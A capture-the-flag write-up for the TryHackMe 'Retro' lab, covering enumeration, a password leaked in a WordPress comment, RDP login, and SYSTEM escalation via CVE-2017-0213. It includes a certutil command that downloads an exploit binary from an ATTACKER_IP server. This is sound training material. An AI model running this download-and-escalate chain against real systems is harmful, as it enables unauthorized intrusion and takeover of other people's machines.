# TryHackMe - Retro

* **Platform:** TryHackMe
* **Room:** Retro
* **Difficulty:** Easy
* **Tools Used:** Nmap, Gobuster, curl, xfreerdp, certutil, CVE-2017-0213


## TL;DR Summary

```txt
       Port Enumeration
              ↓
       Web Directory Enumeration
              ↓
          WordPress Blog
              ↓
       Wade Password Disclosure
              ↓
            RDP Access
              ↓
       Windows Build Enumeration
              ↓
         CVE-2017-0213
              ↓
            SYSTEM
```

This write-up documents one of the room’s available routes, not every possible solution.

## Enumeration

Set the target IP:

```bash
export ip=10.10.10.10
```

Run an Nmap scan:

```bash
nmap -Pn -sC -sV -p- $ip
80/tcp    open  http          Microsoft IIS httpd 10.0
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info:
|   Target_Name: RETROWEB
|   Product_Version: 10.0.14393
```

The scan revealed HTTP on port `80` and RDP on port `3389`. The target is running Windows Server 2016.

Enumerate the web server:

```bash
gobuster dir -u http://$ip/ -w /usr/share/wordlists/dirb/common.txt
/retro                 (Status: 301)
/retro/wp-login.php    (Status: 200)
/retro/index.php       (Status: 200)
```

The `/retro` directory contains a WordPress blog called `Retro Fanatics`.

Check the comments feed:

```bash
curl http://$ip/retro/index.php/comments/feed/
Comment on Ready Player One by Wade
Leaving myself a note here just in case I forget how to spell it: ********************************
```

The comment contains a password reminder written by the user `Wade`.

## Analysis

The comment gives a possible password for the `Wade` account.

The target does not expose SMB or WinRM, but RDP is open on port `3389`. I used the recovered username and password to test RDP access.

## Exploitation

Connect to the target through RDP:

```bash
xfreerdp /v:$ip /u:Wade /p:'********************************' /cert:ignore
[INFO] Successful connection to $ip
[INFO] Logged in as RETROWEB\Wade
```

The RDP session opens as the `Wade` user.

Read the user flag from the desktop:

```bash
type C:\Users\Wade\Desktop\user.txt
********************************
```

Check the current user and privileges:

```bash
whoami
retroweb\wade

whoami /priv
SeChangeNotifyPrivilege          Bypass traverse checking      Enabled
SeIncreaseWorkingSetPrivilege    Increase a process working set Disabled
```

## Privilege Escalation

Check the operating-system build:

```bash
systeminfo
OS Name:                   Microsoft Windows Server 2016 Standard
OS Version:                10.0.14393 N/A Build 14393
System Type:               x64-based PC
```

The system is running an unpatched Windows Server 2016 build. I used the CVE-2017-0213 Windows COM elevation-of-privilege exploit.

Start a web server on the attacker machine:

```bash
python3 -m http.server 8000
Serving HTTP on 0.0.0.0 port 8000
```

Download the exploit on the target:

```bash
certutil -urlcache -split -f http://ATTACKER_IP:8000/CVE-2017-0213_x64.exe C:\Users\Wade\Desktop\e.exe
****  Online  ****
CertUtil: -URLCache command completed successfully.
```

Run the exploit:

```bash
C:\Users\Wade\Desktop>e.exe
Building Library with path: script:C:\Users\Wade\Desktop\run.sct
Found TLB name
Result: 80029C4A
```

The exploit opens a new command prompt with SYSTEM privileges.

Check the current user:

```bash
whoami
nt authority\system
```

List the Administrator desktop:

```bash
dir /a C:\Users\Administrator\Desktop
desktop.ini
root.txt.txt
```

The root flag uses a double extension, so searching for `root.txt` alone does not find it.

Read the complete filename:

```bash
type C:\Users\Administrator\Desktop\root.txt.txt
********************************
```

## What We Learned

* **Web Enumeration:** Hidden directories can expose WordPress installations and useful comments.
* **Credential Disclosure:** A password reminder in a public comment can provide valid remote-access credentials.
* **RDP Access:** Open RDP can be used for interactive access when valid credentials are discovered.
* **Windows Privilege Escalation:** OS build identification helps guide vulnerability research, but a version match alone does not confirm an affected or unpatched system.
* **File Enumeration:** Files with double extensions can be missed when using an incomplete filename.
